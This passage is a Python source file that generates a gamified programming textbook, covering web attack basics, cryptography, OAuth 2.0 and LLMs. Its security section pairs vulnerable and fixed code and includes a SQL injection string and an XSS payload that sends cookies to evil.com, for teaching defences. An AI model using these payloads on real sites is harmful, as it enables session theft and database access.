  const query = "SELECT * FROM hunters WHERE name = '" + req.query.name + "'";
  db.query(query);  // ATTACKER: ?name=' OR '1'='1 returns all hunters
});

// SECURE — parameterized queries
app.get("/hunters", (req, res) => {
  db.query("SELECT * FROM hunters WHERE name = $1", [req.query.name]);
  // The $1 placeholder is sanitized by the DB driver, not string-concatenated.
});''', 'javascript'),
        h4('Cross-Site Scripting (XSS)'),
        *code('''// VULNERABLE — insert user input as HTML
document.getElementById("greeting").innerHTML = "Hello, " + userInput;
// ATTACKER: userInput = "<script>fetch('https://evil.com/steal?c='+document.cookie)</script>"

// SECURE — textContent doesn't parse HTML
document.getElementById("greeting").textContent = "Hello, " + userInput;

// SECURE (React) — JSX auto-escapes by default
function Greeting({ name }) {
  return <div>Hello, {name}</div>;  // safe even if name contains <script>
}

// DON'T use dangerouslySetInnerHTML unless you've sanitized the input
import DOMPurify from "dompurify";
const clean = DOMPurify.sanitize(userInput);''', 'javascript'),
        h4('Cross-Site Request Forgery (CSRF)'),
        body('CSRF tricks an authenticated user into submitting unwanted actions. Fix: use '
             'anti-CSRF tokens (server issues random token, requires it on POST), '
             '<code>SameSite</code> cookies (default in modern browsers), and check '
             '<code>Origin</code>/<code>Referer</code> headers.'),

        h2('8. Bug Bounty Programs'),
        body('Many companies run <b>bug bounty programs</b> — paying external researchers for '
             'responsibly disclosing vulnerabilities. Platforms: HackerOne, Bugcrowd, '
             'Intigriti. Top programs (Google, Meta, Apple) pay $100K+ for critical bugs. '
             'Bug bounties complement internal pentests by adding external perspectives.'),

        h2('9. Your Quest: Pentest a Web App'),
        callout('boss', 'Pentest a web application: (1) run OWASP ZAP baseline scan; (2) '
                'manually test for OWASP Top 10 vulnerabilities; (3) attempt SQL injection '
                'on input fields; (4) test for XSS in user-generated content; (5) check '
                'authentication (default creds, session fixation); (6) write a report with '
                'findings, severity, and remediation. Only test apps you own or have written '
                'permission to test.')[0],
        callout('quest', '<b>QUEST COMPLETE: Penetration Testing Mastery</b><br/>'
                '+200 Developer XP  ·  Skill Unlocked: Offensive Security  ·  '
                'Rank: SSS → SSS+  ·  New Title: "Security Auditor"<br/>'
                'You now think like an attacker. The next Gate awaits: Encryption &amp; Cryptography.')[0],

        *references([
            ('OWASP Top 10', 'https://owasp.org/Top10/'),
            ('OWASP Cheat Sheet Series', 'https://cheatsheetseries.owasp.org/'),
            ('PortSwigger Web Security Academy (free)', 'https://portswigger.net/web-security'),
            ('HackTheBox', 'https://www.hackthebox.com/'),
            ('TryHackMe', 'https://tryhackme.com/'),
            ('OWASP ZAP', 'https://www.zaproxy.org/'),
            ('HackerOne', 'https://www.hackerone.com/'),
        ]),
        PageBreak(),
    ]


def chapter_35_crypto():
    """35. Encryption & Cryptography"""
    return [
        *chapter_header(35, 'Encryption &amp; Cryptography',
                        'Arc 6: Kaiju Defense', 'Rank: SSS → SSS+  ·  +200 XP',
                        'Cryptographic Mastery'),

        callout('system',
            '"Cryptography is the art of secrets. It turns readable into unreadable, known '
            'into unknown. Without it, every secret you transmit is public. Master crypto, '
            'and your data stays yours." — The Developer System')[0],
        spacer(10),

        h2('1. The Cipher — Cryptography Unveiled'),
        body('<b>Cryptography</b> is the practice and study of secure communication techniques '
             'in the presence of adversaries. The word comes from Greek: <i>kryptós</i> '
             '(hidden) + <i>gráphein</i> (writing). Modern cryptography is the foundation of '
             'internet security: HTTPS, encrypted messaging, password storage, blockchain, '
             'digital signatures — all built on cryptographic primitives.'),
        body('<b>Encryption</b> is one branch of cryptography — converting readable data '
             '(plaintext) into unreadable form (ciphertext) using a key. Other branches '
             'include <b>hashing</b> (one-way functions), <b>digital signatures</b> '
             '(proving authenticity), <b>key exchange</b> (establishing shared secrets over '
             'insecure channels), and <b>random number generation</b> (the foundation of all '
             'the above). For developers, the key rule is: <b>never invent your own crypto</b>. '
             'Use established, audited libraries (OpenSSL, libsodium, Web Crypto API).'),

        h2('2. Symmetric vs Asymmetric Encryption'),
        *data_table(
            ['Aspect', 'Symmetric', 'Asymmetric'],
            [
                ['Keys', 'Same key for encrypt + decrypt', 'Public key encrypts, private key decrypts'],
                ['Speed', 'Fast (hardware-accelerated)', 'Slow (100-1000x slower)'],
                ['Key distribution', 'Must share key securely (hard)', 'Public key can be shared openly'],
                ['Algorithms', 'AES, ChaCha20, Blowfish (legacy)', 'RSA, ECC, Diffie-Hellman'],
                ['Use cases', 'Bulk data encryption', 'Key exchange, digital signatures'],
                ['Key size', '128-256 bits', '2048-4096 bits (RSA), 256-521 bits (ECC)'],
            ],
            col_ratios=[0.18, 0.41, 0.41],
        ),
        body('Real-world systems combine both: asymmetric crypto for key exchange (establish a '
             'shared secret), then symmetric crypto for bulk data encryption (fast). This is '
             'how TLS, SSH, and most modern encrypted protocols work.'),

        h2('3. AES — Symmetric Encryption Standard'),
        body('<b>AES</b> (Advanced Encryption Standard) is the symmetric encryption standard, '
             'adopted by NIST in 2001 (FIPS 197). It replaced DES (which became insecure due '
             'to short 56-bit keys). AES supports 128, 192, or 256-bit keys; AES-256 is '
             'recommended for new systems. AES is fast (hardware-accelerated on modern CPUs), '
             'secure (no practical attacks on full AES-256), and universally supported.'),
        *code('''// AES-256-GCM encryption (Node.js Web Crypto API)
import { webcrypto } from "node:crypto";
const { subtle } = webcrypto;

async function encrypt(plaintext, password) {
  // Derive a key from the password (using PBKDF2)
  const salt = webcrypto.getRandomValues(new Uint8Array(16));
  const keyMaterial = await subtle.importKey(
    "raw",
    new TextEncoder().encode(password),
    { name: "PBKDF2" },
    false,
    ["deriveKey"]
  );

  const key = await subtle.deriveKey(
    {
      name: "PBKDF2",
      salt,
      iterations: 100000,    // slow down brute force
      hash: "SHA-256"
    },
    keyMaterial,
    { name: "AES-GCM", length: 256 },
    false,
    ["encrypt", "decrypt"]
  );

  // Generate IV (initialization vector)
  const iv = webcrypto.getRandomValues(new Uint8Array(12));

  // Encrypt
  const ciphertext = await subtle.encrypt(
    { name: "AES-GCM", iv },
    key,
    new TextEncoder().encode(plaintext)
  );

  // Store: salt + iv + ciphertext (all needed to decrypt)
  return { salt, iv, ciphertext };
}''', 'javascript'),
        callout('note', '<b>Always use authenticated encryption</b> (AES-GCM or AES-CBC + HMAC). '
                'Plain AES-CBC without authentication is vulnerable to padding oracle attacks. '
                'AES-GCM (Galois/Counter Mode) provides both confidentiality and integrity in '
                'one operation.')[0],

        h2('4. RSA — The Original Asymmetric Algorithm'),
        body('<b>RSA</b> (Rivest-Shamir-Adleman, 1977) was the first practical asymmetric '
             'encryption algorithm. It\'s based on the mathematical difficulty of factoring '
             'large numbers. RSA is used for: TLS certificates, SSH keys, PGP email encryption, '
             'digital signatures. RSA-2048 is the minimum secure key size in 2024; RSA-4096 '
             'is increasingly recommended. RSA is slow and being phased out in favor of ECC '
             'for new applications.'),
        *code('''// RSA key generation and signing (Node.js)
import { generateKeyPairSync, publicEncrypt, privateDecrypt, sign, verify } from "node:crypto";

// Generate RSA key pair (do this ONCE, store securely)
const { publicKey, privateKey } = generateKeyPairSync("rsa", {
  modulusLength: 4096,
  publicKeyEncoding: { type: "spki", format: "pem" },
  privateKeyEncoding: { type: "pkcs8", format: "pem" }
});

// Encrypt with PUBLIC key, decrypt with PRIVATE key ( confidentiality)
const encrypted = publicEncrypt(publicKey, Buffer.from("secret message"));
const decrypted = privateDecrypt(privateKey, encrypted);

// Sign with PRIVATE key, verify with PUBLIC key ( authenticity)
const signature = sign("sha256", Buffer.from("document"), privateKey);
const isValid = verify("sha256", Buffer.from("document"), publicKey, signature);''', 'javascript'),

        h2('5. ECC — Modern Asymmetric Crypto'),
        body('<b>Elliptic Curve Cryptography</b> (ECC) provides the same security as RSA with '
             'much smaller keys. ECC-256 ≈ RSA-3072 in security. Smaller keys mean faster '
             'operations, less storage, less bandwidth. ECC is used in: modern TLS (curve25519 '
             'for key exchange), SSH (ed25519 keys), Bitcoin/ethereum, Apple iMessage. The '
             'next-generation post-quantum algorithms (NIST selected in 2024) build on ECC\'s '
             'mathematical foundations.'),

        h2('6. Hashing'),
        body('A <b>hash function</b> takes input of any size and produces a fixed-size output '
             '(the hash). Cryptographic hash functions have special properties: deterministic '
             '(same input → same output), fast, one-way (can\'t reverse), collision-resistant '
             '(can\'t find two inputs with same hash), avalanche (small input change → '
             'completely different hash).'),
        *data_table(
            ['Algorithm', 'Output Size', 'Status (2024)', 'Use Case'],
            [
                ['MD5', '128 bits', 'BROKEN — do not use', 'Legacy only (checksums)'],
                ['SHA-1', '160 bits', 'BROKEN — do not use', 'Legacy (Git internals)'],
                ['SHA-256', '256 bits', 'Secure', 'General purpose, TLS, blockchain'],
                ['SHA-3', '256/512 bits', 'Secure (newer)', 'Future-proofing'],
                ['BLAKE3', '256 bits', 'Secure (very fast)', 'High-performance hashing'],
                ['bcrypt', '184 bits', 'Secure (slow)', 'Password hashing'],
                ['Argon2id', '256 bits', 'Best for passwords', 'Password hashing (PHC winner)'],
                ['scrypt', '256 bits', 'Secure', 'Password hashing, memory-hard'],
            ],
            col_ratios=[0.15, 0.15, 0.30, 0.40],
        ),
        callout('boss', '<b>Password Hashing Rules:</b> (1) Never use plain SHA-256 for '
                'passwords — too fast, vulnerable to GPU brute force. (2) Use <b>bcrypt</b> '
                '(min 12 rounds) or <b>Argon2id</b> (recommended by OWASP since 2022). (3) Each '
                'password gets its own salt (bcrypt/Argon2 handle this). (4) Argon2id won the '
                '2015 Password Hashing Competition — use it for new systems.')[0],
        *code('''// Password hashing with Argon2id (Node.js, using argon2 package)
import argon2 from "argon2";

// Hash a password (auto-generates salt)
const hash = await argon2.hash("myPassword123", {
  type: argon2.argon2id,
  memoryCost: 65536,    // 64 MB
  timeCost: 3,          // 3 iterations
  parallelism: 4        // 4 threads
});

// Verify a password against stored hash
const isValid = await argon2.verify(hash, "myPassword123");  // true
const isWrong = await argon2.verify(hash, "wrongPassword");  // false''', 'javascript'),

        h2('7. TLS/SSL — Securing the Web'),
        body('<b>TLS</b> (Transport Layer Security, successor to SSL) secures HTTPS, email '
             '(SMTPS), and many other protocols. TLS provides confidentiality (encryption), '
             'integrity (MAC), and authentication (certificates). The current version is '
             '<b>TLS 1.3</b> (RFC 8446, 2018), which simplified the handshake, removed weak '
             'crypto, and improved performance.'),
        *code('''# Get a free TLS certificate with Let's Encrypt (certbot)
sudo apt install certbot python3-certbot-nginx
sudo certbot --nginx -d example.com -d www.example.com

# Certificates are valid for 90 days, auto-renewed by certbot.timer
sudo systemctl status certbot.timer

# Or use Caddy (auto-TLS, no setup required)
# Caddyfile:
example.com {
  reverse_proxy localhost:3000
  # TLS is automatic, no config needed
}

# Test your TLS config (should get A or A+)
# https://www.ssllabs.com/ssltest/''', 'bash'),

        h2('8. Digital Signatures'),
        body('A <b>digital signature</b> proves that a message was created by a known sender '
             '(authentication) and was not altered in transit (integrity). The sender signs '
             'with their private key; the receiver verifies with the sender\'s public key. '
             'Used in: JWT (RS256), SSH, code signing (npm, Apple App Store), blockchain '
             'transactions, PGP email.'),
        *code('''// Digital signatures with RSA (Node.js)
import { generateKeyPairSync, sign, verify } from "node:crypto";

const { privateKey, publicKey } = generateKeyPairSync("rsa", {
  modulusLength: 2048
});

// Sender signs the message with PRIVATE key
const message = "I, Sung Jin-Woo, authorize this transaction";
const signature = sign("sha256", Buffer.from(message), privateKey);

// Receiver verifies with PUBLIC key
const isValid = verify(
  "sha256",
  Buffer.from(message),
  publicKey,
  signature
);
console.log(isValid);  // true

// Tampered message fails verification
const tampered = "I, someone else, authorize this transaction";
const isTampered = verify("sha256", Buffer.from(tampered), publicKey, signature);
console.log(isTampered);  // false''', 'javascript'),

        h2('9. Your Quest: Implement Crypto'),
        callout('boss', 'Implement cryptographic operations securely: (1) hash passwords with '
                'Argon2id; (2) encrypt sensitive data at rest with AES-256-GCM; (3) sign and '
                'verify JWTs with RSA; (4) generate SSH key pairs (ed25519); (5) set up TLS '
                'with Let\'s Encrypt; (6) audit your crypto with <code>ssllabs.com</code>.')[0],
        callout('quest', '<b>QUEST COMPLETE: Cryptography Mastery</b><br/>'
                '+200 Developer XP  ·  Skill Unlocked: Cryptographic Mastery  ·  '
                'Rank: SSS → SSS+  ·  New Title: "Crypto Master"<br/>'
                'Your secrets now stay secret. The next Gate awaits: OAuth 2.0 Deep Dive.')[0],

        *references([
            ('OWASP Cryptographic Storage Cheat Sheet', 'https://cheatsheetseries.owasp.org/cheatsheets/Cryptographic_Storage_Cheat_Sheet.html'),
            ('CryptoHack (interactive learning)', 'https://cryptohack.org/'),
            ('NIST Cryptographic Standards', 'https://csrc.nist.gov/projects/post-quantum-cryptography'),
            ('Let\'s Encrypt', 'https://letsencrypt.org/'),
            ('libsodium (modern crypto library)', 'https://libsodium.gitbook.io/doc/'),
            ('Cryptopals Crypto Challenges', 'https://cryptopals.com/'),
        ]),
        PageBreak(),
    ]


def chapter_36_oauth():
    """36. OAuth 2.0 Deep Dive"""
    return [
        *chapter_header(36, 'OAuth 2.0 Deep Dive',
                        'Arc 6: Kaiju Defense', 'Rank: SSS → SSS+  ·  +250 XP',
                        'Authorization Mastery'),

        callout('system',
            '"OAuth 2.0 is the language of delegated access. \'Let this app read my GitHub '
            'repos, but not my password.\' Master the flows, and you give users control over '
            'their data without sacrificing security." — The Developer System')[0],
        spacer(10),

        h2('1. The Delegation — OAuth 2.0 Unveiled'),
        body('<b>OAuth 2.0</b> (RFC 6749, 2012) is the industry-standard authorization framework. '
             'It lets a user grant a third-party application limited access to their resources '
             'on another service, without sharing their password. When you click "Login with '
             'Google" or "Connect GitHub," that\'s OAuth 2.0 in action.'),
        body('OAuth 2.0 is <b>authorization</b>, not <b>authentication</b>. The two are '
             'distinct: authorization says "what can this app do?"; authentication says "who '
             'is this user?" <b>OpenID Connect (OIDC)</b> is a thin layer on top of OAuth 2.0 '
             'that adds authentication — it provides an <code>id_token</code> (JWT) that '
             'contains the user\'s identity claims. Most "Login with X" buttons use OIDC.'),
        callout('note', '<b>OAuth 2.1</b> is in draft as of 2024. It consolidates and simplifies '
                'the spec, deprecating several less-secure flows (Implicit, ROPC). For new '
                'projects, follow OAuth 2.1 best practices even before it\'s finalized.')[0],

        h2('2. The Cast of Characters'),
        *data_table(
            ['Role', 'Description', 'Example'],
            [
                ['Resource Owner', 'The user who owns the data', 'You (the GitHub user)'],
                ['Client', 'The app requesting access', 'A third-party CI tool'],
                ['Authorization Server', 'Issues access tokens', 'GitHub\'s OAuth server'],
                ['Resource Server', 'Hosts the protected data', 'GitHub\'s API'],
                ['Access Token', 'Credential used to access resources', 'Bearer token, JWT'],
                ['Refresh Token', 'Long-lived token to get new access tokens', 'Stored server-side'],
                ['Authorization Code', 'Short-lived code exchanged for tokens', 'Sent via URL redirect'],
                ['Scopes', 'Permissions requested by the client', '<code>repo</code>, <code>user:email</code>'],
            ],
            col_ratios=[0.22, 0.40, 0.38],
        ),

        h2('3. The Flows (Grant Types)'),
        body('OAuth 2.0 defines several <b>flows</b> (grant types) for different scenarios. '
             'Choosing the right flow is critical for security.'),
        *data_table(
            ['Flow', 'Use Case', 'Security Notes'],
            [
                ['Authorization Code', 'Server-side web apps (with backend)', 'Safe — code exchanged server-side'],
                ['Authorization Code + PKCE', 'SPAs, mobile apps, all clients', 'Recommended for all new clients'],
                ['Client Credentials', 'Server-to-server (no user)', 'Safe — client_id + client_secret'],
                ['Device Code', 'Devices without browser (TVs, IoT)', 'Safe — user authorizes on phone'],
                ['Refresh Token', 'Get new access token when expired', 'Safe — used with all flows above'],
                ['Implicit (deprecated)', 'Was used for SPAs (no backend)', 'INSECURE — removed in OAuth 2.1'],
                ['Resource Owner Password (deprecated)', 'Was used for first-party apps', 'INSECURE — removed in OAuth 2.1'],
            ],
            col_ratios=[0.28, 0.32, 0.40],
        ),

        h2('4. Authorization Code + PKCE (The Recommended Flow)'),
        body('<b>Authorization Code Flow with PKCE</b> (Proof Key for Code Exchange, RFC 7636) '
             'is the recommended flow for <b>all</b> client types in 2024 — web SPAs, mobile '
             'apps, native apps, even server-side apps. PKCE prevents authorization code '
             'interception attacks by binding the code to a verifier that only the original '
             'client knows.'),
        *code('''// PKCE flow — modern standard for all client types

// Step 1: Client generates code_verifier and code_challenge
const codeVerifier = generateRandomString(64);  // 43-128 chars
const codeChallenge = base64Url(sha256(codeVerifier));  // S256 method

// Step 2: Redirect user to authorization server
const authUrl = new URL("https://github.com/login/oauth/authorize");
authUrl.searchParams.set("response_type", "code");
authUrl.searchParams.set("client_id", CLIENT_ID);
authUrl.searchParams.set("redirect_uri", REDIRECT_URI);
authUrl.searchParams.set("scope", "repo user:email");
authUrl.searchParams.set("state", randomState);            // CSRF protection
authUrl.searchParams.set("code_challenge", codeChallenge);
authUrl.searchParams.set("code_challenge_method", "S256");

window.location.href = authUrl.toString();

// Step 3: User authorizes, server redirects back with code
// https://yourapp.com/callback?code=abc123&state=randomState

// Step 4: Verify state matches (CSRF check)
if (params.get("state") !== randomState) throw new Error("State mismatch");

// Step 5: Exchange code + verifier for tokens
const tokenResponse = await fetch("https://github.com/login/oauth/access_token", {
  method: "POST",
  headers: { "Content-Type": "application/json", "Accept": "application/json" },
  body: JSON.stringify({
    grant_type: "authorization_code",
    client_id: CLIENT_ID,
    code: params.get("code"),
    redirect_uri: REDIRECT_URI,
    code_verifier: codeVerifier  // proves we initiated the request
  })
});

const { access_token, refresh_token, expires_in } = await tokenResponse.json();''', 'javascript'),

        h2('5. Client Credentials Flow (Server-to-Server)'),
        body('When a backend service needs to access another service\'s API without user '
             'involvement, use the <b>Client Credentials</b> flow. The client authenticates '
             'with its <code>client_id</code> and <code>client_secret</code>, and receives an '
             'access token scoped to its own permissions.'),
        *code('''// Client Credentials flow — server-to-server
const tokenResponse = await fetch("https://auth.example.com/oauth/token", {
  method: "POST",
  headers: {
    "Content-Type": "application/x-www-form-urlencoded",
    "Authorization": "Basic " + Buffer.from(`${CLIENT_ID}:${CLIENT_SECRET}`).toString("base64")
  },
  body: new URLSearchParams({
    grant_type: "client_credentials",
    scope: "read:hunters write:hunters"
  })
});

const { access_token, expires_in } = await tokenResponse.json();

// Use the token for service-to-service API calls
const apiResponse = await fetch("https://api.example.com/hunters", {
  headers: { "Authorization": `Bearer ${access_token}` }
});''', 'javascript'),

        h2('6. Token Types'),
        *data_table(
            ['Token', 'Purpose', 'Lifetime', 'Storage'],
            [
                ['Access Token', 'API calls on behalf of user', 'Short (15 min - 1 hour)', 'Memory or sessionStorage'],
                ['Refresh Token', 'Get new access tokens', 'Long (days - weeks)', 'httpOnly cookie (web) or secure storage (mobile)'],
                ['ID Token (OIDC)', 'Prove user identity (JWT)', 'Short (1 hour)', 'Verified by client, then discarded'],
            ],
            col_ratios=[0.20, 0.30, 0.25, 0.25],
        ),
        callout('boss', '<b>Token Security Rules:</b><br/>'
                '(1) Access tokens: store in memory (best) or sessionStorage (acceptable). Never '
                'localStorage (XSS can steal them).<br/>'
                '(2) Refresh tokens: store in httpOnly, secure, SameSite=Strict cookies. They\'re '
                'long-lived and high-value.<br/>'
                '(3) Always use HTTPS — tokens in URLs are leaked via Referer headers.<br/>'
                '(4) Use short access token lifetimes (15 min) + refresh tokens (7 days).<br/>'
                '(5) Implement token revocation endpoint for logout and breach response.<br/>'
                '(6) Sign JWTs with RS256 (asymmetric) — verifier doesn\'t need the secret.')[0],

        h2('7. OpenID Connect (OIDC)'),
        body('<b>OpenID Connect</b> (OIDC) is an identity layer on top of OAuth 2.0. While '
             'OAuth 2.0 is for authorization ("what can this app do?"), OIDC is for '
             'authentication ("who is this user?"). OIDC adds an <code>id_token</code> — a '
             'JWT containing user identity claims (sub, email, name, picture). The '
             '<code>openid</code> scope requests OIDC; without it, you\'re doing plain OAuth 2.0.'),
        *code('''// OIDC flow — same as Auth Code + PKCE, but with openid scope
const authUrl = new URL("https://accounts.google.com/o/oauth2/v2/auth");
authUrl.searchParams.set("response_type", "code");
authUrl.searchParams.set("client_id", CLIENT_ID);
authUrl.searchParams.set("redirect_uri", REDIRECT_URI);
authUrl.searchParams.set("scope", "openid profile email");   // openid = OIDC
authUrl.searchParams.set("code_challenge", codeChallenge);
authUrl.searchParams.set("code_challenge_method", "S256");
authUrl.searchParams.set("state", randomState);

// Token response includes id_token (in addition to access_token + refresh_token)
const { access_token, id_token, refresh_token } = await exchangeCodeForToken(code);

// id_token is a JWT — verify signature, then extract user info
const claims = jwt.verify(id_token, googlePublicKey, { algorithms: ["RS256"] });
// claims = {
//   sub: "123456789",
//   email: "user@example.com",
//   email_verified: true,
//   name: "Sung Jin-Woo",
//   picture: "https://...",
//   iss: "https://accounts.google.com",
//   aud: CLIENT_ID,
//   exp: 1234567890,
//   iat: 1234567000
// }''', 'javascript'),

        h2('8. Implementing OAuth Providers'),
        body('Two ways to add OAuth to your app:'),
        *bullet_list([
            '<b>Use an OAuth provider library:</b> Passport.js (Node), NextAuth.js/Auth.js (Next.js), Spring Security OAuth (Java), Authlib (Python). These handle the flows, token validation, and provider integrations for you.',
            '<b>Use a managed auth service:</b> Auth0, Clerk, Supabase Auth, AWS Cognito, Firebase Auth, Stytch. They provide UI, multi-provider support, MFA, and analytics out of the box. Best for most apps.',
        ]),
        *code('''// NextAuth.js (Auth.js) — easiest way to add OAuth to Next.js
// app/api/auth/[...nextauth]/route.ts
import NextAuth from "next-auth";
import GitHubProvider from "next-auth/providers/github";
import GoogleProvider from "next-auth/providers/google";

const handler = NextAuth({
  providers: [
    GitHubProvider({
      clientId: process.env.GITHUB_ID,
      clientSecret: process.env.GITHUB_SECRET,
      scope: "read:user user:email"
    }),
    GoogleProvider({
      clientId: process.env.GOOGLE_ID,
      clientSecret: process.env.GOOGLE_SECRET,
      authorization: { params: { scope: "openid profile email" } }
    })
  ],
  callbacks: {
    async jwt({ token, account, user }) {
      if (account) {
        token.accessToken = account.access_token;
        token.idToken = account.id_token;
      }
      return token;
    },
    async session({ session, token }) {
      session.accessToken = token.accessToken;
      return session;
    }
  }
});

export { handler as GET, handler as POST };''', 'typescript'),

        h2('9. Your Quest: Implement OAuth'),
        callout('boss', 'Implement OAuth in a real app: (1) register your app with a provider '
                '(Google, GitHub); (2) implement Authorization Code + PKCE flow; (3) handle '
                'the callback and exchange code for tokens; (4) store tokens securely; '
                '(5) use access token to call the provider\'s API; (6) implement refresh token '
                'rotation; (7) add logout with token revocation.')[0],
        callout('quest', '<b>QUEST COMPLETE: OAuth 2.0 Mastery</b><br/>'
                '+250 Developer XP  ·  Skill Unlocked: Authorization Mastery  ·  '
                'Rank: SSS → SSS+  ·  New Title: "Auth Master"<br/>'
                'Your users now delegate safely. The next Arc awaits: Shadow Throne.')[0],

        *references([
            ('OAuth 2.0 RFC 6749', 'https://datatracker.ietf.org/doc/html/rfc6749'),
            ('OAuth 2.1 Draft', 'https://datatracker.ietf.org/doc/html/draft-ietf-oauth-v2-1'),
            ('OpenID Connect', 'https://openid.net/connect/'),
            ('PKCE RFC 7636', 'https://datatracker.ietf.org/doc/html/rfc7636'),
            ('Auth.js (NextAuth)', 'https://authjs.dev/'),
            ('OAuth 2.0 Simplified (book)', 'https://www.oauth.com/'),
            ('OWASP OAuth Cheat Sheet', 'https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html'),
        ]),
        PageBreak(),
    ]


def chapter_37_llm():
    """37. LLM Fine-tuning"""
    return [
        *chapter_header(37, 'LLM Fine-tuning',
                        'Arc 7: Shadow Throne', 'Rank: SSS → SSS+  ·  +300 XP',
                        'AI Mastery'),

        callout('system',
            '"The throne of shadows is built on intelligence — artificial and human. Large '
            'Language Models are the new sorcery. Master them, and your apps gain powers that '
            'were science fiction a decade ago." — The Developer System')[0],
        spacer(10),

        h2('1. The New Sorcery — LLMs Unveiled'),
        body('A <b>Large Language Model</b> (LLM) is a neural network trained on massive text '
             'corpora to predict the next token in a sequence. Through this simple objective, '
             'LLMs learn grammar, facts, reasoning, code, and emergent behaviors. The current '
             'era began with GPT-3 (OpenAI, June 2020, 175B parameters) and accelerated with '
             'ChatGPT (November 2022), which brought LLMs to mainstream attention.'),
        body('Today\'s leading LLMs include <b>OpenAI GPT-4o</b>, <b>Anthropic Claude 3.5 '
             'Sonnet</b>, <b>Google Gemini 1.5 Pro</b>, <b>Meta Llama 3.1</b> (open weights), '
             '<b>Mistral Large 2</b> (open weights), and many others. Each has different '
             'strengths: GPT-4o for general capability, Claude for long context and writing, '
             'Gemini for multimodal (text + image + video), Llama for self-hosted deployments. '
             'For most developers, the choice is "call an API" vs "self-host an open model" — '
             'a tradeoff of cost, control, and capability.'),

        h2('2. LLM Providers'),
        *data_table(
            ['Provider', 'Models', 'Access', 'Notable Feature'],
            [
                ['OpenAI', 'GPT-4o, GPT-4o-mini, o1', 'API', 'Most popular, broad ecosystem'],
                ['Anthropic', 'Claude 3.5 Sonnet, Haiku, Opus', 'API', '200K context window, strong reasoning'],
                ['Google', 'Gemini 1.5 Pro, Flash', 'API', 'Multimodal (text + image + video + audio)'],
                ['Meta', 'Llama 3.1 (8B, 70B, 405B)', 'Open weights', 'Self-hostable, strong open-source'],
                ['Mistral', 'Mistral Large, Mixtral 8x7B', 'Open weights + API', 'European, Mixture-of-Experts'],
                ['Cohere', 'Command R+', 'API', 'Tuned for RAG and enterprise'],
                ['DeepSeek', 'DeepSeek V3, R1', 'Open weights + API', 'Strong reasoning at low cost'],
                ['Together AI', 'Many open models', 'API (hosted)', 'Open-source models as a service'],
            ],
            col_ratios=[0.15, 0.27, 0.20, 0.38],
        ),

        h2('3. Calling LLM APIs'),
        *code('''// OpenAI API (Node.js, using openai package)
import OpenAI from "openai";

const openai = new OpenAI({ apiKey: process.env.OPENAI_API_KEY });

// Basic completion
const completion = await openai.chat.completions.create({
  model: "gpt-4o-mini",
  messages: [
    { role: "system", content: "You are a helpful assistant for hunters." },
    { role: "user", content: "What's the best strategy against a dragon-rank gate?" }
  ],
  temperature: 0.7,    // 0 = deterministic, 1 = creative
  max_tokens: 500
});

console.log(completion.choices[0].message.content);

// Streaming (token-by-token)
const stream = await openai.chat.completions.create({
  model: "gpt-4o-mini",
  messages: [{ role: "user", content: "Tell me a story" }],
  stream: true
});

for await (const chunk of stream) {
  process.stdout.write(chunk.choices[0]?.delta?.content || "");
}''', 'javascript'),

        h2('4. Fine-tuning vs RAG vs Prompting'),
        body('Three approaches to customize an LLM for your domain. Choose based on the '
             'problem:'),
        *data_table(
            ['Approach', 'How It Works', 'When to Use', 'Cost'],
            [
                ['Prompt Engineering', 'Craft better prompts (system prompt, examples)', 'Quick experiments, general tasks', 'Free'],
                ['RAG (Retrieval-Augmented Generation)', 'Retrieve relevant docs, inject into prompt', 'Domain-specific knowledge that changes often', 'Low (embedding + vector DB)'],
                ['Fine-tuning', 'Continue training on your data', 'Custom behavior, format, tone', 'Medium-High (GPU required)'],
                ['Pre-training', 'Train from scratch', 'New language/domain (rare)', 'Very High (millions of $)'],
            ],
            col_ratios=[0.22, 0.32, 0.30, 0.16],
        ),
        callout('tip', '<b>Start with RAG, not fine-tuning.</b> RAG is cheaper, faster to '
                'iterate, and works for 90% of "make the LLM know my data" use cases. Fine-tune '
                'only when RAG isn\'t enough — usually for behavior/style customization, not '
                'knowledge injection.')[0],

        h2('5. RAG — Retrieval-Augmented Generation'),
        body('<b>RAG</b> retrieves relevant documents from your knowledge base, then injects '
             'them into the LLM\'s context. The LLM grounds its response in the retrieved '
             'documents, reducing hallucinations and enabling domain-specific answers without '
             'fine-tuning. RAG is the standard pattern for "chat with your docs" applications.'),
        *code('''// RAG pipeline (simplified)
import OpenAI from "openai";
import { Pinecone } from "@pinecone-database/pinecone";

const openai = new OpenAI();
const pinecone = new Pinecone({ apiKey: process.env.PINECONE_API_KEY });
const index = pinecone.index("hunter-knowledge");

// Step 1: Index documents (do this once when documents are added)
async function indexDocument(text, metadata) {
  const embedding = await openai.embeddings.create({
    model: "text-embedding-3-small",
    input: text
  });

  await index.upsert([{
    id: metadata.id,
    values: embedding.data[0].embedding,
    metadata: { text, ...metadata }
  }]);
}

// Step 2: At query time, retrieve relevant docs
async function ragQuery(question) {
  // Embed the question
  const questionEmbedding = await openai.embeddings.create({
    model: "text-embedding-3-small",
    input: question
  });

  // Find similar documents
  const results = await index.query({
    vector: questionEmbedding.data[0].embedding,
    topK: 5,
    includeMetadata: true
  });

  // Construct prompt with retrieved context
  const context = results.matches.map(m => m.metadata.text).join("\\n\\n");
  const prompt = `Answer based on this context:\\n\\n${context}\\n\\nQuestion: ${question}`;

  // Get LLM response
  const response = await openai.chat.completions.create({
    model: "gpt-4o-mini",
    messages: [
      { role: "system", content: "Answer questions using only the provided context." },
      { role: "user", content: prompt }
    ]
  });

  return response.choices[0].message.content;
}''', 'javascript'),

        h2('6. Fine-tuning Methods'),
        body('When fine-tuning is the right choice, there are several methods ranging from '
             'cheap to expensive:'),
        *data_table(
            ['Method', 'How It Works', 'Cost', 'Quality'],
            [
                ['Full fine-tuning', 'Update all model weights', 'Very high (all params)', 'Best, but expensive'],
                ['LoRA (Low-Rank Adaptation)', 'Train small "adapter" matrices on top of frozen model', 'Low', 'Near-full quality'],
                ['QLoRA', 'LoRA on quantized model (4-bit)', 'Very low', 'Good for limited GPU'],
                ['PEFT (Parameter-Efficient Fine-Tuning)', 'Family including LoRA, Prefix Tuning, P-Tuning', 'Low', 'Varies by method'],
                ['Instruction tuning', 'Fine-tune on (instruction, output) pairs', 'Medium', 'Custom behavior'],
            ],
            col_ratios=[0.25, 0.32, 0.18, 0.25],
        ),
        *code('''// Fine-tuning with OpenAI API
import OpenAI from "openai";
import fs from "fs";

const openai = new OpenAI();

// Step 1: Prepare training data (JSONL file)
// training_data.jsonl:
